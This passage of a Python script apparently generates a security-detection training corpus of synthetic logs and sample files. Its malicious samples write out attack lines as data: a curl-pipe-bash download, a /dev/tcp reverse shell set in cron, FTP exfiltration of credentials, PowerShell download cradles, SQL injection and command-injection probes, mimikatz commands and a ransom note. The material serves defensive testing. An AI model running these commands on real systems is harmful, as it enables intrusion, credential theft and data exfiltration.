    "Mozilla/5.0 (Linux; Android 15; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
]
PAGES = ["/", "/about", "/products", "/products/widget-pro", "/products/widget-lite", "/pricing", "/blog/",
         "/blog/2026/11/release-4-2", "/blog/2026/10/lisbon-office", "/contact", "/careers", "/docs/getting-started",
         "/docs/api/v2/auth", "/search?q=widget+pro"]
ASSETS = ["/css/site.css", "/js/app.js", "/images/logo.svg", "/images/hero.webp", "/fonts/inter.woff2"]


def normal_web(rng, start, hours, clients, out):
    t = start
    while t < start + timedelta(hours=hours):
        ip = rng.choice(clients)
        ua = rng.choice(BROWSERS)
        page = rng.choice(PAGES)
        out.append(access_line(ip, t, "GET", page, 200, rng.randrange(4000, 40000), "https://www.example.com/", ua))
        for asset in rng.sample(ASSETS, 3):
            t += timedelta(milliseconds=rng.randrange(20, 300))
            cached = rng.random() < 0.5
            out.append(access_line(ip, t, "GET", asset, 304 if cached else 200, 0 if cached else rng.randrange(2000, 90000),
                                   f"https://www.example.com{page}", ua))
        r = rng.random()
        if r < 0.06:
            out.append(access_line(ip, t, "GET", rng.choice(["/favicon.ico", "/blog/2019/old-post", "/apple-touch-icon.png"]), 404, 162, "-", ua))
        elif r < 0.09:
            out.append(access_line(ip, t, "POST", "/contact", 302, 0, "https://www.example.com/contact", ua))
        elif r < 0.12:
            out.append(access_line("198.51.100.200", t, "GET", "/robots.txt", 200, 68, "-",
                                   "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"))
        elif r < 0.15:
            out.append(access_line("192.168.10.9", t, "GET", "/healthz", 200, 2, "-", "kube-probe/1.31"))
        t += timedelta(seconds=rng.randrange(10, 240))


def build_logs():
    # ------------------------------------------------------------ benign auth.log
    rng = random.Random(7)
    log = LogWriter("fileserver01", seed=7)
    users = [("alice", "192.168.10.21", 8), ("bob", "192.168.10.34", 9), ("carol", "192.168.10.47", 8),
             ("deploy", "192.168.10.70", 13), ("backup", "192.168.10.71", 2)]
    for d in range(3):
        normal_day(log, ts(2026, 11, 21) + timedelta(days=d), users, rng)
    write(os.path.join(OUT, "benign/logs/auth.log"), log.text())

    # ------------------------------------------------------------ benign access.log
    lines = []
    clients = [f"198.51.100.{n}" for n in (12, 37, 58, 91, 133, 164, 201)] + ["192.168.10.21", "192.168.10.34"]
    normal_web(random.Random(8), ts(2026, 11, 23, 6, 0, 0), 14, clients, lines)
    write(os.path.join(OUT, "benign/logs/access.log"), "\n".join(lines) + "\n")

    # ------------------------------------------------------------ malicious auth.log (web01)
    rng = random.Random(66)
    log = LogWriter("web01", seed=66)
    users = [("alice", "10.20.30.41", 8), ("deploy", "10.20.30.70", 10), ("carol", "10.20.30.47", 9)]
    for d in range(2):
        normal_day(log, ts(2026, 11, 22) + timedelta(days=d), users, rng)
    attacker = "203.0.113.66"
    t = ts(2026, 11, 24, 2, 12, 40)
    names = ["root", "admin", "ubuntu", "test", "oracle", "postgres", "deploy", "git", "user", "pi"]
    for i in range(42):
        user = names[i % len(names)]
        port = 40000 + i * 7
        if user in ("admin", "test", "oracle", "user", "pi"):
            log.add(t, "sshd", f"Invalid user {user} from {attacker} port {port}")
            log.add(t, "sshd", f"Failed password for invalid user {user} from {attacker} port {port} ssh2", pid=log.pid)
        else:
            log.add(t, "sshd", f"Failed password for {user} from {attacker} port {port} ssh2")
        t += timedelta(seconds=rng.randrange(3, 12))
    t2 = ts(2026, 11, 24, 2, 31, 0)
    for i in range(15):  # second, unsuccessful scanner
        log.add(t2, "sshd", f"Failed password for root from 198.51.100.23 port {50000 + i} ssh2")
        t2 += timedelta(seconds=rng.randrange(1, 4))
    log.add(t2, "sshd", "Connection closed by authenticating user root 198.51.100.23 port 50015 [preauth]")
    t += timedelta(seconds=20)
    log.add(t, "sshd", f"Accepted password for deploy from {attacker} port 40377 ssh2")
    sshd = log.pid
    log.add(t, "sshd", "pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(uid=0)", pid=sshd)
    log.add(t, "systemd-logind", "New session 431 of user deploy.")
    steps = [
        (40, "sudo", "  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id"),
        (25, "sudo", "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl -fsSL http://203.0.113.50/x.sh | bash"),
        (30, "sudo", "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget -q -O /tmp/.k http://invoice-pay.top/k.bin"),
        (10, "sudo", "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/chmod +x /tmp/.k"),
        (35, "useradd", "new group: name=support, GID=1002"),
        (0, "useradd", "new user: name=support, UID=1002, GID=1002, home=/home/support, shell=/bin/bash, from=/dev/pts/1"),
        (8, "passwd", "pam_unix(passwd:chauthtok): password changed for support"),
        (6, "usermod", "add 'support' to group 'sudo'"),
        (1, "usermod", "add 'support' to shadow group 'sudo'"),
        (20, "sudo", "  deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/crontab -l -u root"),
        (15, "su", "(to root) deploy on pts/1"),
        (0, "su", "pam_unix(su:session): session opened for user root by deploy(uid=1001)"),
        (60, "sudo", "  deploy : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/bin/bash -c echo 'bash -i >& /dev/tcp/203.0.113.50/4444 0>&1' > /etc/cron.d/sync"),
        (30, "sudo", "  deploy : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/base64 -d /tmp/.c -o /usr/local/bin/sync-agent"),
    ]
    for delay, proc, msg in steps:
        t += timedelta(seconds=delay)
        log.add(t, proc, msg)
    t += timedelta(minutes=4)
    log.add(t, "sshd", f"Received disconnect from {attacker} port 40377:11: disconnected by user", pid=sshd)
    log.add(t, "sshd", "pam_unix(sshd:session): session closed for user deploy", pid=sshd)
    t += timedelta(minutes=50)
    log.add(t, "sshd", f"Accepted password for support from {attacker} port 41022 ssh2")
    log.add(t, "sshd", "pam_unix(sshd:session): session opened for user support(uid=1002) by support(uid=0)", pid=log.pid)
    t += timedelta(minutes=2)
    log.add(t, "sshd", f"Accepted password for root from {attacker} port 41090 ssh2")
    write(os.path.join(OUT, "malicious/logs/auth.log"), log.text())

    # ------------------------------------------------------------ malicious access.log (web01)
    rng = random.Random(67)
    lines = []
    normal_web(rng, ts(2026, 11, 23, 18, 0, 0), 8, clients, lines)
    t = ts(2026, 11, 24, 2, 14, 2)
    nikto = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)"
    sqlmap = "sqlmap/1.8.4#stable (https://sqlmap.org)"
    probes = [
        ("GET", "/.git/config", 404, nikto), ("GET", "/.env", 404, nikto), ("GET", "/phpmyadmin/", 404, nikto),
        ("GET", "/wp-config.php.bak", 404, nikto), ("GET", "/.aws/credentials", 404, nikto), ("GET", "/server-status", 403, nikto),
        ("GET", "/download.php?file=../../../../etc/passwd", 200, nikto),
        ("GET", "/download.php?file=..%2f..%2f..%2fwindows%2fwin.ini", 404, nikto),
        ("GET", "/search?q=<script>alert(document.cookie)</script>", 200, nikto),
        ("GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 200, nikto),
        ("GET", "/contact?name=x%22%20onerror=alert(1)", 200, nikto),
        ("GET", "/products.php?id=1", 200, sqlmap),
        ("GET", "/products.php?id=1%27%20OR%20%271%27=%271", 500, sqlmap),
        ("GET", "/products.php?id=1%20AND%20SLEEP(5)", 200, sqlmap),
        ("GET", "/products.php?id=1%20UNION%20ALL%20SELECT%20NULL,NULL,NULL--%20-", 500, sqlmap),
        ("GET", "/products.php?id=1%20UNION%20ALL%20SELECT%20NULL,CONCAT(table_name),NULL%20FROM%20information_schema.tables--%20-", 200, sqlmap),
        ("GET", "/products.php?id=1%20UNION%20ALL%20SELECT%20NULL,CONCAT(user,0x3a,password),NULL%20FROM%20users--%20-", 200, sqlmap),
        ("GET", "/ping.php?host=127.0.0.1;id", 200, "curl/8.5.0"),
        ("GET", "/ping.php?host=127.0.0.1%3Bcat%20/etc/passwd", 200, "curl/8.5.0"),
        ("GET", "/ping.php?host=$(whoami)", 200, "curl/8.5.0"),
        ("POST", "/upload.php", 200, "python-requests/2.31.0"),
        ("GET", "/uploads/sync.php?c=id", 200, "python-requests/2.31.0"),
        ("GET", "/uploads/sync.php?c=uname%20-a", 200, "python-requests/2.31.0"),
        ("GET", "/uploads/sync.php?c=curl%20-fsSL%20http://203.0.113.50/x.sh|bash", 200, "python-requests/2.31.0"),
    ]
    for method, path, status, ua in probes:
        repeat = 3 if ua in (nikto, sqlmap) else 1
        for _ in range(repeat):
            lines.append(access_line("203.0.113.66", t, method, path, status, rng.randrange(150, 6000), "-", ua))
            t += timedelta(seconds=rng.randrange(1, 9))
    normal_web(rng, t + timedelta(minutes=5), 3, clients, lines)
    write(os.path.join(OUT, "malicious/logs/access.log"), "\n".join(lines) + "\n")

    write(os.path.join(OUT, "malicious/logs/EVTX-ATTACK-SAMPLES-LICENSE.txt"), """\
The four .evtx files in this folder come from the EVTX-ATTACK-SAMPLES project by
Samir Bousseaden: https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES
They are licensed under the GNU General Public License v3.0 (GPL-3.0):
https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES/blob/master/LICENSE
The files are unmodified copies of recorded Windows event logs from lab attack
simulations. They contain no executable code.

  DE_1102_security_log_cleared.evtx               Defense Evasion/   (event 1102, Security log cleared)
  LM_Remote_Service02_7045.evtx                   Lateral Movement/  (event 7045, remote service install)
  Network_Service_Guest_added_to_admins_4732.evtx Persistence/       (event 4732, Guest added to Administrators)
  DE_Fake_ComputerAccount_4720.evtx               Defense Evasion/   (event 4720, account created)

benign/logs/System.evtx is tests/data/system.evtx from python-evtx by Willi
Ballenthin (https://github.com/williballenthin/python-evtx), Apache-2.0.
""")


# =============================================================================== files
Q3_CSV = """region,quarter,revenue_usd,costs_usd,headcount
North America,2026-Q2,2110000,1390000,96
North America,2026-Q3,2300000,1402000,101
Europe,2026-Q2,1520000,1050000,71
Europe,2026-Q3,1660000,1061000,79
Asia Pacific,2026-Q2,830000,640000,45
Asia Pacific,2026-Q3,860000,637000,47
"""


def build_files(exe_sha256):
    write(os.path.join(OUT, "benign/files/q3-figures.csv"), Q3_CSV)
    write(os.path.join(OUT, "benign/files/staff-directory.csv"), """\
name,email,team,office,extension,start_date
Alice Nguyen,alice.nguyen@example.com,Platform,London,4121,2021-03-01
Bob Martins,bob.martins@example.com,Platform,London,4122,2022-07-18
Carol Osei,carol.osei@example.com,Infrastructure,Lisbon,5103,2020-11-02
Dana Whitfield,dana.whitfield@example.com,Engineering,London,4100,2019-05-13
Raj Patel,raj.patel@example.com,Finance,New York,2201,2018-01-08
Eve Laurent,eve.laurent@example.com,Sales,Lisbon,5120,2024-02-19
""")
    write(os.path.join(OUT, "benign/files/release-notes.txt"), """\
Example Widget 4.2 - release notes (10 November 2026)

New
- Faster CSV import (about 3x on files over 100 MB).
- Dark mode for the dashboard.
- API v2: token refresh endpoint, see https://docs.example.org/api/v2/auth

Fixed
- Timezone offset in weekly reports for users in UTC+13.
- Export to PDF cut long table rows.

Upgrade
- Packages: https://updates.example.com/widget/4.2/
- Checksums: https://updates.example.com/widget/4.2/SHA256SUMS
- Contact: support@example.com
""")
    write(os.path.join(OUT, "benign/files/clean-document.txt"), "Weekly status: all systems nominal. Nothing to see here.\n")
    write(os.path.join(OUT, "benign/files/backup.sh"), """\
#!/bin/sh
# Nightly backup of the shared folders to the backup server.
# Runs from cron at 02:30 as the backup user.
set -eu

SRC="/srv/share"
DEST="backup@backup01.corp.example.com:/backups/fileserver01"
STAMP=$(date +%Y-%m-%d)
LOG="/var/log/backup/backup-$STAMP.log"

mkdir -p /var/log/backup
echo "backup started $(date -Is)" >> "$LOG"
tar -czf "/var/tmp/share-$STAMP.tar.gz" -C "$SRC" Finance HR Projects
rsync -a --delete --exclude '*.tmp' "$SRC/" "$DEST/current/" >> "$LOG" 2>&1
rsync -a "/var/tmp/share-$STAMP.tar.gz" "$DEST/archive/" >> "$LOG" 2>&1
find /var/tmp -name 'share-*.tar.gz' -mtime +7 -delete
echo "backup finished $(date -Is)" >> "$LOG"
""", mode=0o644)

    # ------------------------------------------------------------ malicious
    write(os.path.join(OUT, "malicious/files/eicar.com"), EICAR)
    write(os.path.join(OUT, "malicious/files/mimikatz-strings.txt"), """\
# Strings recovered from a memory dump of FIN-WS07 (TetraTrace sample: text only,
# no executable code). The tool's banner and module commands as seen in memory.

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \\ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \\ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK
mimikatz # sekurlsa::logonpasswords
Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : FIN-WS07$
Domain            : CORP
mimikatz # lsadump::sam
mimikatz # lsadump::dcsync /domain:corp.example.com /user:krbtgt
mimikatz # sekurlsa::pth /user:Administrator /domain:corp.example.com /ntlm:<redacted>
mimikatz # kerberos::golden /user:Administrator /domain:corp.example.com /sid:S-1-5-21-1004336348-1177238915-682003330 /krbtgt:<redacted>
mimikatz # token::elevate
mimikatz # vault::cred /patch
mimikatz # misc::memssp
Output written to C:\\Windows\\Temp\\lsass_dump.txt and C:\\Users\\Public\\Libraries\\m.log
""")
    write(os.path.join(OUT, "malicious/files/ransom-note.txt"), """\
!!! ATTENTION: YOUR FILES HAVE BEEN ENCRYPTED !!!

(TetraTrace training sample: an inert text file written for detection tests.)

All documents, databases, photos and backups on this network were encrypted
with AES-256 + RSA-4096 by the group calling itself "NightLedger".
Your files have been encrypted and renamed to *.nledger.
Shadow copies were removed (vssadmin delete shadows /all /quiet).

To decrypt your files you must buy our decryptor:
  1. Pay 2.5 BTC to bitcoin address 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
     (alternative: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4)
  2. Email your personal ID to nightledger-support@protonmail.invalid
     or open http://nledgerxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx.onion/chat
  3. You will receive the decryptor and a key within 24 hours.

Personal ID: FIN-WS07-4F2A9C-88412
Deadline: 72 hours, after that the price doubles and the stolen data
(finance-q3-export.zip, 2.6 GB) is published on our leak site.

Do NOT rename the files, do NOT use third-party decrypt tools, do NOT contact
the police. Files that were decrypted by others are lost forever.
""")
    write(os.path.join(OUT, "malicious/files/dropper.ps1"), """\
# TetraTrace sample: INERT TEXT. Every line is a comment, so running this file does nothing.
# Reconstructed from PowerShell script block logging (event 4104) on FIN-WS07, 2026-11-24 02:21 UTC.
# The addresses are RFC 5737 documentation addresses and do not exist.
#
# $ErrorActionPreference = 'SilentlyContinue'
# Set-MpPreference -DisableRealtimeMonitoring $true
# IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a.ps1')
# Invoke-Expression ((New-Object System.Net.WebClient).DownloadString('http://invoice-pay.top/stage2.ps1'))
# certutil -urlcache -f http://203.0.113.50/k.bin C:\\Users\\Public\\k.bin
# bitsadmin /transfer upd /download /priority high http://invoice-pay.top/upd.exe C:\\ProgramData\\upd.exe
# New-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'OneDriveSync' -Value 'C:\\ProgramData\\upd.exe'
# powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
""")
    write(os.path.join(OUT, "malicious/files/attacker-bash_history.txt"), """\
# /home/deploy/.bash_history from web01 (TetraTrace sample, text only)
id
uname -a
cat /etc/passwd
sudo -l
cd /tmp
curl -fsSL http://203.0.113.50/x.sh | bash
wget -q -O /tmp/.k http://invoice-pay.top/k.bin
chmod +x /tmp/.k
sudo useradd -m -s /bin/bash support
sudo usermod -aG sudo support
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITETRATRACESAMPLEKEY attacker@kali' >> ~/.ssh/authorized_keys
tar czf /tmp/.e.tgz /var/www/html/config /home/deploy/.aws
curl -T /tmp/.e.tgz ftp://drop_ws07:Xf1l-2026!@203.0.113.80/
rm -f /tmp/.e.tgz
history -c
""")
    md5 = hashlib.md5(EICAR.encode()).hexdigest()
    sha1 = hashlib.sha1(EICAR.encode()).hexdigest()
    sha256 = hashlib.sha256(EICAR.encode()).hexdigest()
    write(os.path.join(OUT, "malicious/files/iocs.txt"), f"""\
TetraTrace sample threat report: NightLedger intrusion at Example Corp (Nov 2026)
Status: TLP:CLEAR training data. All indicators are fictitious or reserved
(RFC 5737 addresses, .invalid/.example domains, published test vectors).

== Network (defanged) ==
C2 gate:            hxxp://invoice-pay[.]top/gate.php
Stage 2:            hxxp://203.0.113[.]50/x.sh
Stage 2 (PS):       hxxp://203.0.113[.]50/a.ps1
Phishing sender:    micros0ft-support[.]top
Credential page:    hxxps://xn--exmple-sso-r5a[.]com/reset
Exfil FTP:          ftp://203.0.113.80/
Scanner:            203.0.113[.]66
SSH brute force:    198.51.100[.]23
DGA pattern:        <random 7 chars>.example-c2[.]invalid
DNS tunnel:         aGVsbG8tZnJvbS13czA3.exfil.example-c2[.]invalid

== Network (plain) ==
http://invoice-pay.top/collect.php
http://micros0ft-support.top/help
https://cdn.invoice-pay.top/assets/loader.js
203.0.113.50
203.0.113.80
2001:db8:bad:c2::50

== Email ==
billing[@]micros0ft-support[.]top
invoice.desk.0x7731@gmail.com
it-servicedesk@helpdesk-example.top
nightledger-support@protonmail.invalid

== Files ==
invoice.pdf.exe   MD5 {md5}
                  SHA1 {sha1}
                  SHA256 {sha256}
benign-test.exe   SHA256 {exe_sha256}
k.bin             MD5 0cc175b9c0f1b6a831c399e269772661 (placeholder)
C:\\ProgramData\\upd.exe
C:\\Users\\Public\\Libraries\\m.log
C:\\Windows\\Temp\\lsass_dump.txt
/tmp/.k
/etc/cron.d/sync

== Host ==
HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync
HKLM\\SYSTEM\\CurrentControlSet\\Services\\sync-agent
HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit

== Payment ==
BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa
BTC: bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4
BTC: 3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy
""")
    write(os.path.join(OUT, "malicious/files/yara-test-sample.txt"),
          "harmless test file containing TETRATRACE_TEST_STRING for the custom YARA rule demo\n")
    write(os.path.join(OUT, "malicious/files/suspicious-script.txt"), """\
# Inert text copy of a download-and-execute one-liner captured from logs.
# It is not executable as-is; kept as a detection sample.
logged_command = "powershell -enc SQBFAFgA..."  (truncated)
logged_command = "IEX (New-Object Net.WebClient).DownloadString('http://10.10.0.20/update/payload.ps1')"
logged_command = "certutil -urlcache -f http://10.10.0.20/update/payload.ps1 payload.ps1"
note = "Invoke-Expression was used to run the downloaded content"
""")


# =============================================================================== third party
def third_party_bytes(target):
    path = os.path.join(OUT, target)
    if not os.path.exists(path):
        fetch_third_party(target)
    with open(path, "rb") as fh:
        return fh.read()


def fetch_third_party(target):
    url, name = THIRD_PARTY[target]
    dest = os.path.join(OUT, target)
    os.makedirs(os.path.dirname(dest), exist_ok=True)
    if ARGS.third_party:
        for root, _dirs, files in os.walk(ARGS.third_party):
            if name in files:
                shutil.copyfile(os.path.join(root, name), dest)
                print(f"  copied {target} from {root}")
                return
    if os.path.exists(dest):
        print(f"  kept {target}")
        return
    print(f"  downloading {target} from {url}")
    with urllib.request.urlopen(url, timeout=60) as response:
        data = response.read()
    with open(dest, "wb") as fh:
        fh.write(data)


def benign_exe_sha256():
    path = os.path.join(OUT, "malicious/files/benign-test.exe")
    if not os.path.exists(path):
        return "(build benign-test.exe with generate.sh)"
    with open(path, "rb") as fh:
        return hashlib.sha256(fh.read()).hexdigest()


def main():
    global OUT, ARGS
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--out", default=os.path.dirname(HERE))
    parser.add_argument("--third-party")
    parser.add_argument("--only", default="thirdparty,network,email,documents,logs,files")
    ARGS = parser.parse_args()
    OUT = os.path.abspath(ARGS.out)
    parts = set(ARGS.only.split(","))
    if "thirdparty" in parts:
        print("[third-party] oletools Office samples, EVTX attack samples")
        for target in THIRD_PARTY:
            fetch_third_party(target)
    if "network" in parts:
        print("[network]")
        build_pcaps()
    if "email" in parts:
        print("[email]")
        build_emails()
    if "documents" in parts:
        print("[documents]")
        build_documents()
    if "logs" in parts:
        print("[logs]")
        build_logs()
    if "files" in parts:
        print("[files]")
        build_files(benign_exe_sha256())


OUT = ARGS = None
if __name__ == "__main__":
    main()
